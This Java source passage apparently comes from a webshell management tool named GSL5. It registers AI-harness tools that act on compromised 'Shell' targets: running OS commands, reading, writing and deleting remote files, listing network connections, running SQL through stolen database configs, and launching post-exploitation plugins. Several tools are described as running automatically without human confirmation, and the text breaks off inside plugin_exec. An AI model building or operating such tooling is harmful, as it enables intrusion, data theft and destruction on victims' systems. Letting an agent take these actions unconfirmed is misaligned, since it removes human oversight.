package core.web.harness;

import com.google.gson.JsonArray;
import com.google.gson.JsonElement;
import com.google.gson.JsonObject;
import core.Db;
import core.Encoding;
import core.imp.Payload;
import core.shell.GDatabaseResult;
import core.shell.GFile;
import core.shell.ShellEntity;
import core.ui.component.model.DbInfo;
import core.web.AuditHelper;
import core.web.WebJson;
import core.web.harness.HarnessModels.HarnessTool;
import core.web.harness.HarnessModels.OutputSink;
import core.web.harness.HarnessModels.RunCancellation;
import core.web.harness.HarnessModels.RunContext;
import core.web.harness.HarnessModels.ToolResult;
import core.web.plugin.WebPlugin;
import core.web.plugin.WebPluginRegistry;
import core.web.session.DirectJdbcHelper;
import core.web.session.ShellSession;
import core.web.session.ShellSessionManager;
import core.web.tunnel.TunnelManager;
import java.io.File;
import java.io.FileInputStream;
import java.io.RandomAccessFile;
import java.nio.charset.Charset;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Arrays;
import java.util.Collections;
import java.util.HashMap;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Vector;
import java.util.regex.Pattern;

/**
 * In-process GSL5 Native Tool Registry.
 * Invokes ShellSessionManager, Payload, WebPluginRegistry, TunnelManager, and Db directly
 * with zero HTTP/MCP loopback overhead.
 */
public final class NativeToolRegistry {

    private static final int MAX_TEXT_READ_BYTES = 2 * 1024 * 1024;
    private static final Pattern SAFE_READONLY_SQL = Pattern.compile(
            "^\\s*(?:--[^\\n]*\\n\\s*|/\\*.*?\\*/\\s*)*(SELECT|SHOW|DESC|DESCRIBE|EXPLAIN|PRAGMA)\\b.*",
            Pattern.CASE_INSENSITIVE | Pattern.DOTALL
    );
    private static final Pattern MUTATING_SQL = Pattern.compile(
            "\\b(INSERT|UPDATE|DELETE|DROP|ALTER|TRUNCATE|CREATE|REPLACE|GRANT|REVOKE|EXEC|EXECUTE|CALL|INTO\\s+OUTFILE|INTO\\s+DUMPFILE|LOAD_FILE)\\b",
            Pattern.CASE_INSENSITIVE
    );

    private static final Map<String, String> LINUX_TCP_STATES;
    static {
        Map<String, String> m = new HashMap<String, String>();
        m.put("01", "ESTABLISHED");
        m.put("02", "SYN_SENT");
        m.put("03", "SYN_RECV");
        m.put("04", "FIN_WAIT1");
        m.put("05", "FIN_WAIT2");
        m.put("06", "TIME_WAIT");
        m.put("07", "CLOSE");
        m.put("08", "CLOSE_WAIT");
        m.put("09", "LAST_ACK");
        m.put("0A", "LISTEN");
        m.put("0B", "CLOSING");
        LINUX_TCP_STATES = Collections.unmodifiableMap(m);
    }

    private final ShellSessionManager sessionManager;
    private final WebPluginRegistry pluginRegistry;
    private final TunnelManager tunnelManager;
    private final List<HarnessTool> tools;

    public NativeToolRegistry(ShellSessionManager sessionManager, WebPluginRegistry pluginRegistry, TunnelManager tunnelManager) {
        this.sessionManager = sessionManager;
        this.pluginRegistry = pluginRegistry;
        this.tunnelManager = tunnelManager;
        List<HarnessTool> list = new ArrayList<HarnessTool>();
        list.add(buildShellListTool());
        list.add(buildShellAddTool());
        list.add(buildShellEditTool());
        list.add(buildShellTestTool());
        list.add(buildShellBasicsTool());
        list.add(buildShellExecTool());
        list.add(buildFileListTool());
        list.add(buildFileReadTool());
        list.add(buildFileWriteTool());
        list.add(buildFileDeleteTool());
        list.add(buildFileDownloadTool());
        list.add(buildFileUploadTool());
        list.add(buildNetstatListTool());
        list.add(buildDbConfigsTool());
        list.add(buildDbQueryTool());
        list.add(buildPluginListTool());
        list.add(buildPluginExecTool());
        list.add(buildTunnelListTool());
        this.tools = Collections.unmodifiableList(list);
    }

    public List<HarnessTool> listTools() {
        return tools;
    }

    public List<Map<String, Object>> catalogSummary() {
        List<Map<String, Object>> out = new ArrayList<Map<String, Object>>(tools.size());
        for (HarnessTool t : tools) {
            Map<String, Object> m = new LinkedHashMap<String, Object>();
            m.put("name", t.name());
            m.put("source", t.source());
            m.put("risk", t.risk());
            m.put("description", t.description());
            out.add(m);
        }
        return out;
    }

    // ---- Helpers ----

    private static abstract class BaseNativeTool implements HarnessTool {
        private final String name;
        private final String description;
        private final String risk;
        private final JsonObject schema;

        BaseNativeTool(String name, String description, String risk, JsonObject schema) {
            this.name = name;
            this.description = description;
            this.risk = risk;
            this.schema = schema;
        }

        @Override public String name() { return name; }
        @Override public String source() { return "native"; }
        @Override public String serverId() { return null; }
        @Override public String description() { return description; }
        @Override public JsonObject inputSchema() { return schema; }
        @Override public String risk() { return risk; }
    }

    private static String resolveShellId(JsonObject args, RunContext ctx) {
        String s = argStr(args, "shellId", "");
        if (!s.isEmpty()) return s;
        if (ctx != null && ctx.shellId != null && !ctx.shellId.isEmpty()) {
            return ctx.shellId;
        }
        throw new IllegalArgumentException("未绑定目标 Shell，请先在抽屉顶部选择 Shell 或在参数中提供 shellId");
    }

    private static String argStr(JsonObject args, String key, String def) {
        if (args == null || !args.has(key) || args.get(key).isJsonNull()) return def;
        return args.get(key).getAsString();
    }

    private static int argInt(JsonObject args, String key, int def) {
        if (args == null || !args.has(key) || args.get(key).isJsonNull()) return def;
        try { return args.get(key).getAsInt(); } catch (Exception e) { return def; }
    }

    private static JsonObject schema(String[] required, Object... propPairs) {
        JsonObject root = new JsonObject();
        root.addProperty("type", "object");
        JsonObject props = new JsonObject();
        for (int i = 0; i + 2 < propPairs.length; i += 3) {
            String k = String.valueOf(propPairs[i]);
            String type = String.valueOf(propPairs[i + 1]);
            String desc = String.valueOf(propPairs[i + 2]);
            JsonObject p = new JsonObject();
            p.addProperty("type", type);
            p.addProperty("description", desc);
            props.add(k, p);
        }
        root.add("properties", props);
        if (required != null && required.length > 0) {
            JsonArray req = new JsonArray();
            for (String r : required) req.add(r);
            root.add("required", req);
        }
        return root;
    }

    // ---- 1. shell_list ----

    private HarnessTool buildShellListTool() {
        return new BaseNativeTool(
                "shell_list",
                "列出 GSL5 中已保存的 Shell 目标及其分组、Payload 类型与在线状态。",
                "read",
                schema(null, "groupId", "string", "可选分组路径，如 / 或 /prod")
        ) {
            @Override
            public ToolResult execute(JsonObject args, RunContext ctx, RunCancellation signal, OutputSink outputSink) {
                long t0 = System.currentTimeMillis();
                String groupId = argStr(args, "groupId", "");
                Vector<Vector<String>> rows = (groupId.isEmpty() || "/".equals(groupId))
                        ? Db.getAllShell()
                        : Db.getAllShell(groupId);
                Map<String, String> groups = Db.getAllShellGroups();
                List<Map<String, Object>> items = new ArrayList<Map<String, Object>>();
                if (rows != null && rows.size() > 1) {
                    Vector<String> cols = rows.get(0);
                    for (int i = 1; i < rows.size(); i++) {
                        Vector<String> r = rows.get(i);
                        Map<String, Object> m = new LinkedHashMap<String, Object>();
                        for (int c = 0; c < cols.size() && c < r.size(); c++) {
                            String col = cols.get(c);
                            if ("id".equals(col) || "url".equals(col) || "payload".equals(col)
                                    || "cryption".equals(col) || "remark".equals(col)) {
                                m.put(col, r.get(c));
                            }
                        }
                        String sid = String.valueOf(m.get("id"));
                        m.put("groupId", groups.getOrDefault(sid, "/"));
                        m.put("online", sessionManager.isOnline(sid));
                        items.add(m);
                    }
                }
                String json = WebJson.GSON.toJson(items);
                outputSink.emit(json);
                return ToolResult.ok("共 " + items.size() + " 个 Shell 目标", json, System.currentTimeMillis() - t0);
            }
        };
    }

    // ---- 2. shell_basics ----

    private HarnessTool buildShellBasicsTool() {
        return new BaseNativeTool(
                "shell_basics",
                "获取目标 Shell 的基础系统信息（OS、当前用户、当前目录、Web 根目录、临时目录、环境变量等）。",
                "read",
                schema(null, "shellId", "string", "可选，默认使用当前绑定 Shell")
        ) {
            @Override
            public ToolResult execute(JsonObject args, RunContext ctx, RunCancellation signal, OutputSink outputSink) throws Exception {
                signal.throwIfAborted();
                long t0 = System.currentTimeMillis();
                String shellId = resolveShellId(args, ctx);
                ShellEntity raw = Db.getOneShell(shellId);
                if (raw != null && DirectJdbcHelper.isDirectJdbc(raw) && !ctx.isAdmin) {
                    return ToolResult.error("仅管理员可访问直连 JDBC Shell", System.currentTimeMillis() - t0);
                }
                ShellSession session = sessionManager.getOrCreate(shellId);
                ShellEntity sh = session.ensureInitialized();
                Map<String, Object> info = session.refreshBasicsSnapshot(sh);
                if (info.get("currentDir") != null && (ctx.currentDir == null || ctx.currentDir.isEmpty())) {
                    ctx.currentDir = String.valueOf(info.get("currentDir"));
                }
                ctx.shellBasics = info;
                AuditHelper.logForUser(ctx.username, sh, "[AI-Harness] shell_basics", shellId);
                String text = WebJson.GSON.toJson(info);
                outputSink.emit(text);
                String summary = String.valueOf(info.getOrDefault("osInfo", "OK"))
                        + " | user=" + String.valueOf(info.getOrDefault("currentUser", "-"));
                return ToolResult.ok(summary, text, System.currentTimeMillis() - t0);
            }
        };
    }

    // ---- 3. shell_exec ----

    private HarnessTool buildShellExecTool() {
        return new BaseNativeTool(
                "shell_exec",
                "在目标 Shell 上执行操作系统命令（支持自动追踪目录）。自动执行，无需人工确认。",
                "exec",
                schema(new String[]{"command"},
                        "command", "string", "要执行的单条操作系统命令",
                        "currentDir", "string", "可选工作目录，默认沿用当前目录",
                        "execMode", "string", "可选 EASY（默认）或 NO_MODE",
                        "shellId", "string", "可选，默认使用当前绑定 Shell")
        ) {
            @Override
            public ToolResult execute(JsonObject args, RunContext ctx, RunCancellation signal, OutputSink outputSink) throws Exception {
                signal.throwIfAborted();
                long t0 = System.currentTimeMillis();
                String command = argStr(args, "command", "").trim();
                if (command.isEmpty()) {
                    return ToolResult.error("command 不能为空", System.currentTimeMillis() - t0);
                }
                String shellId = resolveShellId(args, ctx);
                String execMode = argStr(args, "execMode", "EASY");
                String reqDir = argStr(args, "currentDir", ctx.currentDir == null ? "" : ctx.currentDir);

                ShellEntity sh = sessionManager.requirePayloadInitialized(shellId);
                Payload pl = sh.getPayloadModule();
                signal.throwIfAborted();

                Map<String, Object> res = execPayloadCommand(pl, command, execMode, reqDir);
                String out = String.valueOf(res.getOrDefault("output", ""));
                String nextDir = String.valueOf(res.getOrDefault("currentDir", ""));
                if (!nextDir.isEmpty()) {
                    ctx.currentDir = nextDir;
                }
                AuditHelper.logCmdForUser(ctx.username, sh, "[AI-Harness] " + command, out);
                if (!out.isEmpty()) {
                    outputSink.emit(out);
                }
                long elapsed = System.currentTimeMillis() - t0;
                String sum = out.trim().isEmpty()
                        ? ("命令已执行 (无输出, dir=" + nextDir + ")")
                        : ("$ " + command);
                return ToolResult.ok(sum, out.isEmpty() ? "(no stdout/stderr output)" : out, elapsed);
            }
        };
    }

    private static Map<String, Object> execPayloadCommand(Payload pl, String rawCmd, String execMode, String clientDir) {
        String trimmed = rawCmd.trim();
        boolean isWin = false;
        try { isWin = pl.isWindows(); } catch (Throwable ignored) {}
        String curDir = (clientDir != null && !clientDir.trim().isEmpty()) ? clientDir.trim() : "";
        if (curDir.isEmpty()) {
            try { curDir = pl.currentDir(); } catch (Throwable ignored) {}
        }
        String nextDir = curDir;
        String output;
        boolean easy = !"NO_MODE".equalsIgnoreCase(execMode);
        String low = trimmed.toLowerCase(Locale.ROOT);
        boolean isCd = "cd".equals(low) || low.startsWith("cd ") || low.startsWith("cd\t")
                || (isWin && trimmed.matches("^[A-Za-z]:$"));
        boolean alreadyWrapped = low.startsWith("cmd ") || low.startsWith("cmd.exe ")
                || low.startsWith("sh ") || low.startsWith("/bin/");

        if (easy && isCd) {
            String m1 = "__GSL5D1__";
            String m2 = "__GSL5D2__";
            String probe = isWin
                    ? (curDir.isEmpty() ? trimmed + "&&echo " + m1 + "&&cd&&echo " + m2 : "cd /d \"" + curDir + "\" & " + trimmed + "&&echo " + m1 + "&&cd&&echo " + m2)
                    : (curDir.isEmpty() ? trimmed + " && echo " + m1 + " && pwd && echo " + m2 : "cd \"" + curDir + "\" && " + trimmed + " && echo " + m1 + " && pwd && echo " + m2);
            String finalCmd = isWin ? ("cmd /c " + probe) : ("sh -c " + shellSingleQuote(probe));
            String rawOut = pl.execCommand(finalCmd);
            if (rawOut == null) rawOut = "";
            int p1 = rawOut.indexOf(m1);
            int p2 = p1 >= 0 ? rawOut.indexOf(m2, p1 + m1.length()) : -1;
            if (p1 >= 0 && p2 > p1) {
                String extracted = rawOut.substring(p1 + m1.length(), p2).trim();
                if (!extracted.isEmpty()) {
                    nextDir = extracted.replace("\r", "").split("\n")[0].trim();
                }
                output = (rawOut.substring(0, p1) + rawOut.substring(p2 + m2.length())).trim();
            } else {
                output = rawOut;
            }
        } else if (easy && !alreadyWrapped) {
            String inner = curDir.isEmpty()
                    ? trimmed
                    : (isWin ? "cd /d \"" + curDir + "\" & " + trimmed : "cd \"" + curDir + "\" && " + trimmed);
            String finalCmd = isWin ? ("cmd /c " + inner) : ("sh -c " + shellSingleQuote(inner));
            output = pl.execCommand(finalCmd);
        } else {
            output = pl.execCommand(trimmed);
        }

        Map<String, Object> res = new LinkedHashMap<String, Object>();
        res.put("output", output == null ? "" : output);
        res.put("currentDir", nextDir == null ? "" : nextDir);
        return res;
    }

    private static String shellSingleQuote(String s) {
        return "'" + s.replace("'", "'\"'\"'") + "'";
    }

    // ---- 4. file_list ----

    private HarnessTool buildFileListTool() {
        return new BaseNativeTool(
                "file_list",
                "列出目标机器指定目录下的文件与子目录（包含大小、修改时间、权限）。留空列出当前目录。",
                "read",
                schema(null,
                        "path", "string", "目标远程目录路径，留空使用当前目录",
                        "shellId", "string", "可选，默认使用当前绑定 Shell")
        ) {
            @Override
            public ToolResult execute(JsonObject args, RunContext ctx, RunCancellation signal, OutputSink outputSink) throws Exception {
                signal.throwIfAborted();
                long t0 = System.currentTimeMillis();
                String shellId = resolveShellId(args, ctx);
                ShellEntity sh = sessionManager.requirePayloadInitialized(shellId);
                Payload pl = sh.getPayloadModule();
                boolean isWin = false;
                try { isWin = pl.isWindows(); } catch (Throwable ignored) {}
                String path = normalizeRemotePath(argStr(args, "path", ""), isWin);
                if (path.isEmpty()) {
                    path = normalizeRemotePath(pl.currentDir(), isWin);
                }
                GFile[] files = pl.getFile(path);
                List<Map<String, Object>> items = new ArrayList<Map<String, Object>>();
                if (files != null) {
                    for (int i = 0; i < files.length; i++) {
                        GFile gf = files[i];
                        if (gf == null) continue;
                        String abs = normalizeRemotePath(gf.getAbsolutePath(), isWin);
                        if (i == 0 && (gf.getName() == null || gf.getName().trim().isEmpty()
                                || ".".equals(gf.getName().trim()) || path.equalsIgnoreCase(abs))) {
                            continue;
                        }
                        Map<String, Object> m = new LinkedHashMap<String, Object>();
                        m.put("name", gf.getName());
                        m.put("path", abs);
                        m.put("type", gf.isDirectory() ? "dir" : "file");
                        m.put("size", gf.length());
                        m.put("perm", gf.getPermission());
                        m.put("mtime", gf.lastModifiedStr());
                        items.add(m);
                    }
                }
                Map<String, Object> payload = new LinkedHashMap<String, Object>();
                payload.put("path", path);
                payload.put("count", items.size());
                payload.put("items", items);
                AuditHelper.logForUser(ctx.username, sh, "[AI-Harness] file_list", path);
                String json = WebJson.GSON.toJson(payload);
                outputSink.emit(json);
                return ToolResult.ok(path + " (" + items.size() + " 项)", json, System.currentTimeMillis() - t0);
            }
        };
    }

    // ---- 5. file_read ----

    private HarnessTool buildFileReadTool() {
        return new BaseNativeTool(
                "file_read",
                "读取目标机器上的文本文件内容（上限 2MB，超长自动头尾截断给模型）。",
                "read",
                schema(new String[]{"path"},
                        "path", "string", "目标远程文件绝对路径",
                        "encoding", "string", "可选编码，默认 Auto",
                        "shellId", "string", "可选，默认使用当前绑定 Shell")
        ) {
            @Override
            public ToolResult execute(JsonObject args, RunContext ctx, RunCancellation signal, OutputSink outputSink) throws Exception {
                signal.throwIfAborted();
                long t0 = System.currentTimeMillis();
                String reqPath = argStr(args, "path", "").trim();
                if (reqPath.isEmpty()) {
                    return ToolResult.error("path 不能为空", System.currentTimeMillis() - t0);
                }
                String shellId = resolveShellId(args, ctx);
                ShellEntity sh = sessionManager.requirePayloadInitialized(shellId);
                Payload pl = sh.getPayloadModule();
                boolean isWin = false;
                try { isWin = pl.isWindows(); } catch (Throwable ignored) {}
                String path = normalizeRemotePath(reqPath, isWin);
                long sz = -1L;
                try { sz = pl.getFileSize(path); } catch (Throwable ignored) {}
                if (sz > MAX_TEXT_READ_BYTES) {
                    return ToolResult.error("文件超过 2MB 在线读取上限 (" + sz + " bytes)", System.currentTimeMillis() - t0);
                }
                byte[] data = pl.downloadFile(path);
                if (data == null) {
                    return ToolResult.error("读取文件失败或文件不存在: " + path, System.currentTimeMillis() - t0);
                }
                if (data.length > MAX_TEXT_READ_BYTES) {
                    return ToolResult.error("文件超过 2MB 上限 (" + data.length + " bytes)", System.currentTimeMillis() - t0);
                }
                String enc = argStr(args, "encoding", "");
                String text;
                if (enc.isEmpty() || "Auto".equalsIgnoreCase(enc)) {
                    text = Encoding.getEncoding(sh).Decoding(data);
                } else {
                    Charset cs;
                    try { cs = Charset.forName(enc); } catch (Exception e) { cs = StandardCharsets.UTF_8; }
                    text = new String(data, cs);
                }
                AuditHelper.logForUser(ctx.username, sh, "[AI-Harness] file_read", path);
                outputSink.emit(text);
                return ToolResult.ok(path + " (" + data.length + " bytes)", text, System.currentTimeMillis() - t0);
            }
        };
    }

    // ---- 6. file_write ----

    private HarnessTool buildFileWriteTool() {
        return new BaseNativeTool(
                "file_write",
                "向目标机器写入或覆盖文本文件（自动执行，无需人工确认）。",
                "write",
                schema(new String[]{"path", "content"},
                        "path", "string", "目标远程文件绝对路径",
                        "content", "string", "要写入的文本内容",
                        "encoding", "string", "可选编码，默认 UTF-8",
                        "shellId", "string", "可选，默认使用当前绑定 Shell")
        ) {
            @Override
            public ToolResult execute(JsonObject args, RunContext ctx, RunCancellation signal, OutputSink outputSink) throws Exception {
                signal.throwIfAborted();
                long t0 = System.currentTimeMillis();
                String reqPath = argStr(args, "path", "").trim();
                String content = argStr(args, "content", "");
                if (reqPath.isEmpty()) {
                    return ToolResult.error("path 不能为空", System.currentTimeMillis() - t0);
                }
                String shellId = resolveShellId(args, ctx);
                ShellEntity sh = sessionManager.requirePayloadInitialized(shellId);
                Payload pl = sh.getPayloadModule();
                boolean isWin = false;
                try { isWin = pl.isWindows(); } catch (Throwable ignored) {}
                String path = normalizeRemotePath(reqPath, isWin);
                String enc = argStr(args, "encoding", "UTF-8");
                Charset cs;
                try { cs = Charset.forName(enc); } catch (Exception e) { cs = StandardCharsets.UTF_8; }
                byte[] bytes = content.getBytes(cs);
                boolean ok = pl.uploadFile(path, bytes);
                AuditHelper.logForUser(ctx.username, sh, "[AI-Harness] file_write", path + " (" + bytes.length + " bytes, ok=" + ok + ")");
                if (!ok) {
                    return ToolResult.error("写入远程文件失败: " + path, System.currentTimeMillis() - t0);
                }
                String msg = "已写入 " + path + " (" + bytes.length + " bytes)";
                outputSink.emit(msg);
                return ToolResult.ok(msg, msg, System.currentTimeMillis() - t0);
            }
        };
    }

    // ---- 6.5 file_delete ----

    private HarnessTool buildFileDeleteTool() {
        return new BaseNativeTool(
                "file_delete",
                "删除目标机器上的指定文件或目录（目录按 Payload 实现处理；自动执行，无需人工确认）。",
                "write",
                schema(new String[]{"path"},
                        "path", "string", "要删除的目标远程文件或目录绝对路径",
                        "shellId", "string", "可选，默认使用当前绑定 Shell")
        ) {
            @Override
            public ToolResult execute(JsonObject args, RunContext ctx, RunCancellation signal, OutputSink outputSink) throws Exception {
                signal.throwIfAborted();
                long t0 = System.currentTimeMillis();
                String reqPath = argTrim(args, "path", "");
                if (reqPath.isEmpty()) {
                    return ToolResult.error("path 不能为空", elapsedSince(t0));
                }
                String shellId = resolveShellId(args, ctx);
                ShellEntity sh = sessionManager.requirePayloadInitialized(shellId);
                Payload pl = sh.getPayloadModule();
                boolean isWin = false;
                try { isWin = pl.isWindows(); } catch (Throwable ignored) {}
                String path = normalizeRemotePath(reqPath, isWin);
                if (path.isEmpty() || "/".equals(path) || "\\".equals(path)
                        || (isWin && path.matches("^[A-Za-z]:\\\\?$"))) {
                    return ToolResult.error("拒绝删除根目录: " + path, elapsedSince(t0));
                }
                boolean existed = false;
                try { existed = pl.getFileSize(path) >= 0; } catch (Throwable ignored) {}
                boolean ok = pl.deleteFile(path);
                AuditHelper.logForUser(ctx.username, sh, "[AI-Harness] file_delete",
                        path + " (ok=" + ok + ")");
                if (!ok) {
                    return ToolResult.error("删除失败（文件不存在或无权限）: " + path, elapsedSince(t0));
                }
                Map<String, Object> out = new LinkedHashMap<String, Object>();
                out.put("path", path);
                out.put("deleted", true);
                out.put("existed", existed);
                String json = WebJson.GSON.toJson(out);
                outputSink.emit(json);
                return ToolResult.ok("已删除 " + path, json, elapsedSince(t0));
            }
        };
    }

    // ---- 7. netstat_list ----

    private HarnessTool buildNetstatListTool() {
        return new BaseNativeTool(
                "netstat_list",
                "采集目标机器的 TCP/UDP 监听端口与活跃网络连接（优先解析 /proc/net，兼容 Windows netstat）。",
                "read",
                schema(null, "shellId", "string", "可选，默认使用当前绑定 Shell")
        ) {
            @Override
            public ToolResult execute(JsonObject args, RunContext ctx, RunCancellation signal, OutputSink outputSink) throws Exception {
                signal.throwIfAborted();
                long t0 = System.currentTimeMillis();
                String shellId = resolveShellId(args, ctx);
                ShellEntity sh = sessionManager.requirePayloadInitialized(shellId);
                Payload pl = sh.getPayloadModule();
                boolean isWin = pl.isWindows();
                List<List<String>> rows = new ArrayList<List<String>>();
                if (!isWin) {
                    rows.addAll(parseProcNet(pl, "tcp4", "/proc/net/tcp", false));
                    rows.addAll(parseProcNet(pl, "udp4", "/proc/net/udp", true));
                }
                if (isWin || rows.isEmpty()) {
                    String raw = "";
                    try { raw = pl.execCommand("netstat -an"); } catch (Throwable ignored) {}
                    if ((raw == null || raw.trim().isEmpty()) && isWin) {
                        try { raw = pl.execCommand("cmd /c netstat -an"); } catch (Throwable ignored) {}
                    }
                    if (raw != null) {
                        for (String line : raw.split("\n")) {
                            String t = line.trim();
                            if (t.isEmpty()) continue;
                            String low = t.toLowerCase(Locale.ROOT);
                            if (low.startsWith("tcp") || low.startsWith("udp")) {
                                String[] parts = t.split("\\s+");
                                if (parts.length >= 3) {
                                    String proto = parts[0];
                                    String local = parts[1];
                                    String remote = parts[2];
                                    String state = parts.length >= 4 ? parts[3] : "";
                                    rows.add(Arrays.asList(proto, local, remote, state));
                                }
                            }
                        }
                    }
                }
                AuditHelper.logForUser(ctx.username, sh, "[AI-Harness] netstat_list", "rows=" + rows.size());
                StringBuilder sb = new StringBuilder();
                sb.append("Proto\tLocal Address\tRemote Address\tStatus\n");
                for (List<String> row : rows) {
                    sb.append(String.join("\t", row)).append('\n');
                }
                String text = sb.toString();
                outputSink.emit(text);
                return ToolResult.ok("捕获 " + rows.size() + " 条网络连接", text, System.currentTimeMillis() - t0);
            }
        };
    }

    // ---- 8. db_configs ----

    private HarnessTool buildDbConfigsTool() {
        return new BaseNativeTool(
                "db_configs",
                "列出当前目标 Shell 上已保存的数据库连接配置名称与类型（不含明文密码）。",
                "read",
                schema(null, "shellId", "string", "可选，默认使用当前绑定 Shell")
        ) {
            @Override
            public ToolResult execute(JsonObject args, RunContext ctx, RunCancellation signal, OutputSink outputSink) throws Exception {
                signal.throwIfAborted();
                long t0 = System.currentTimeMillis();
                String shellId = resolveShellId(args, ctx);
                ShellEntity raw = Db.getOneShell(shellId);
                if (raw != null && DirectJdbcHelper.isDirectJdbc(raw) && !ctx.isAdmin) {
                    return ToolResult.error("仅管理员可访问直连 JDBC Shell", System.currentTimeMillis() - t0);
                }
                ShellEntity sh = sessionManager.requireInitialized(shellId);
                List<Map<String, Object>> items = new ArrayList<Map<String, Object>>();
                String[] names = sh.listDatabaseConfigs();
                boolean hasDefault = false;
                if (names != null) {
                    for (String n : names) {
                        DbInfo info = sh.getDbInfo(n);
                        if (info == null) continue;
                        if (DirectJdbcHelper.DEFAULT_CONFIG_NAME.equals(info.getConfigName())) hasDefault = true;
                        items.add(safeDbInfo(info));
                    }
                }
                if (DirectJdbcHelper.isDirectJdbc(sh) && !hasDefault) {
                    items.add(0, safeDbInfo(DirectJdbcHelper.syntheticDefaultDbInfo(sh)));
                }
                String json = WebJson.GSON.toJson(items);
                outputSink.emit(json);
                return ToolResult.ok("共 " + items.size() + " 条数据库配置", json, System.currentTimeMillis() - t0);
            }
        };
    }

    private static Map<String, Object> safeDbInfo(DbInfo info) {
        Map<String, Object> m = new LinkedHashMap<String, Object>();
        m.put("configName", info.getConfigName());
        m.put("databaseType", info.getDatabaseType());
        m.put("host", info.getHost());
        m.put("port", info.getPort());
        m.put("username", info.getUsername());
        m.put("currentDatabase", info.getCurrentDatabase());
        return m;
    }

    // ---- 9. db_query ----

    private HarnessTool buildDbQueryTool() {
        return new BaseNativeTool(
                "db_query",
                "使用目标 Shell 已保存的数据库配置执行 SQL 查询（自动执行，无需人工确认）。",
                "write",
                schema(new String[]{"configName", "sql"},
                        "configName", "string", "已保存的数据库配置名（可先用 db_configs 查询）",
                        "sql", "string", "要执行的 SQL 语句",
                        "execType", "string", "select（默认）或 update",
                        "currentDatabase", "string", "可选覆盖数据库名",
                        "shellId", "string", "可选，默认使用当前绑定 Shell")
        ) {
            @Override
            public String effectiveRisk(JsonObject args) {
                String execType = argStr(args, "execType", "select").trim().toLowerCase(Locale.ROOT);
                String sql = argStr(args, "sql", "").trim();
                if ("select".equals(execType) && !sql.contains(";")
                        && SAFE_READONLY_SQL.matcher(sql).matches()
                        && !MUTATING_SQL.matcher(sql).find()) {
                    return "read";
                }
                return "write";
            }

            @Override
            public ToolResult execute(JsonObject args, RunContext ctx, RunCancellation signal, OutputSink outputSink) throws Exception {
                signal.throwIfAborted();
                long t0 = System.currentTimeMillis();
                String shellId = resolveShellId(args, ctx);
                String configName = argStr(args, "configName", "").trim();
                String sql = argStr(args, "sql", "").trim();
                String execType = argStr(args, "execType", "select").trim();
                if (configName.isEmpty() || sql.isEmpty()) {
                    return ToolResult.error("configName 与 sql 均不能为空", System.currentTimeMillis() - t0);
                }
                ShellEntity raw = Db.getOneShell(shellId);
                if (raw != null && DirectJdbcHelper.isDirectJdbc(raw) && !ctx.isAdmin) {
                    return ToolResult.error("仅管理员可访问直连 JDBC Shell", System.currentTimeMillis() - t0);
                }
                ShellEntity sh = sessionManager.requireInitialized(shellId);
                DbInfo info = sh.getDbInfo(configName);
                if (info == null && DirectJdbcHelper.DEFAULT_CONFIG_NAME.equals(configName) && DirectJdbcHelper.isDirectJdbc(sh)) {
                    info = DirectJdbcHelper.syntheticDefaultDbInfo(sh);
                }
                if (info == null) {
                    return ToolResult.error("未找到数据库配置: " + configName, System.currentTimeMillis() - t0);
                }
                String overrideDb = argStr(args, "currentDatabase", "");
                if (!overrideDb.isEmpty()) info.setCurrentDatabase(overrideDb);

                Map<String, Object> out;
                if (DirectJdbcHelper.isDirectJdbc(sh)) {
                    out = DirectJdbcHelper.execSql(sh, info, execType, sql);
                } else {
                    Payload pl = sh.getPayloadModule();
                    GDatabaseResult result = pl.execSql(info, execType, sql);
                    out = new LinkedHashMap<String, Object>();
                    out.put("columns", result != null && result.getColumnVector() != null ? result.getColumnVector() : Collections.emptyList());
                    out.put("rows", result != null && result.getRowsVector() != null ? result.getRowsVector() : Collections.emptyList());
                }
                AuditHelper.logForUser(ctx.username, sh, "[AI-Harness] db_query(" + execType + ")", sql);
                String json = WebJson.GSON.toJson(out);
                outputSink.emit(json);
                int rowCnt = out.get("rows") instanceof List ? ((List<?>) out.get("rows")).size() : 0;
                return ToolResult.ok("SQL 完成，返回 " + rowCnt + " 行", json, System.currentTimeMillis() - t0);
            }
        };
    }

    // ---- 10. plugin_list ----

    private HarnessTool buildPluginListTool() {
        return new BaseNativeTool(
                "plugin_list",
                "列出当前目标 Shell Payload 支持的 GSL5 后渗透 Web 插件目录及参数定义。",
                "read",
                schema(null, "shellId", "string", "可选，默认使用当前绑定 Shell")
        ) {
            @Override
            public ToolResult execute(JsonObject args, RunContext ctx, RunCancellation signal, OutputSink outputSink) {
                long t0 = System.currentTimeMillis();
                String payload = "";
                String shellId = argStr(args, "shellId", ctx.shellId == null ? "" : ctx.shellId);
                if (!shellId.isEmpty()) {
                    ShellEntity sh = Db.getOneShell(shellId);
                    if (sh != null && sh.getPayload() != null) payload = sh.getPayload();
                }
                List<Map<String, Object>> list = pluginRegistry.listWebPlugins(payload);
                String json = WebJson.GSON.toJson(list);
                outputSink.emit(json);
                return ToolResult.ok("可用插件 " + list.size() + " 个", json, System.currentTimeMillis() - t0);
            }
        };
    }

    // ---- 11. plugin_exec ----

    private HarnessTool buildPluginExecTool() {
        JsonObject s = new JsonObject();
        s.addProperty("type", "object");
        JsonObject props = new JsonObject();
        JsonObject pid = new JsonObject();
        pid.addProperty("type", "string");
        pid.addProperty("description", "插件 ID（先通过 plugin_list 查询）");
        props.add("pluginId", pid);
        JsonObject params = new JsonObject();
        params.addProperty("type", "object");
        params.addProperty("description", "传递给插件的键值对参数");
        props.add("params", params);
        JsonObject sid = new JsonObject();
        sid.addProperty("type", "string");
        sid.addProperty("description", "可选，默认使用当前绑定 Shell");
        props.add("shellId", sid);
        s.add("properties", props);
        JsonArray req = new JsonArray();
        req.add("pluginId");
        s.add("required", req);

        return new BaseNativeTool(
                "plugin_exec",
                "执行指定 GSL5 后渗透插件（自动执行，无需人工确认）。",
                "exec",
                s
        ) {
            @Override
            public ToolResult execute(JsonObject args, RunContext ctx, RunCancellation signal, OutputSink outputSink) throws Exception {
                signal.throwIfAborted();
                long t0 = System.currentTimeMillis();
                String pluginId = argStr(args, "pluginId", "").trim();
                if (pluginId.isEmpty()) {
                    return ToolResult.error("pluginId 不能为空", System.currentTimeMillis() - t0);
                }
                String shellId = resolveShellId(args, ctx);
                WebPlugin plugin = pluginRegistry.get(pluginId);
                if (plugin == null) {
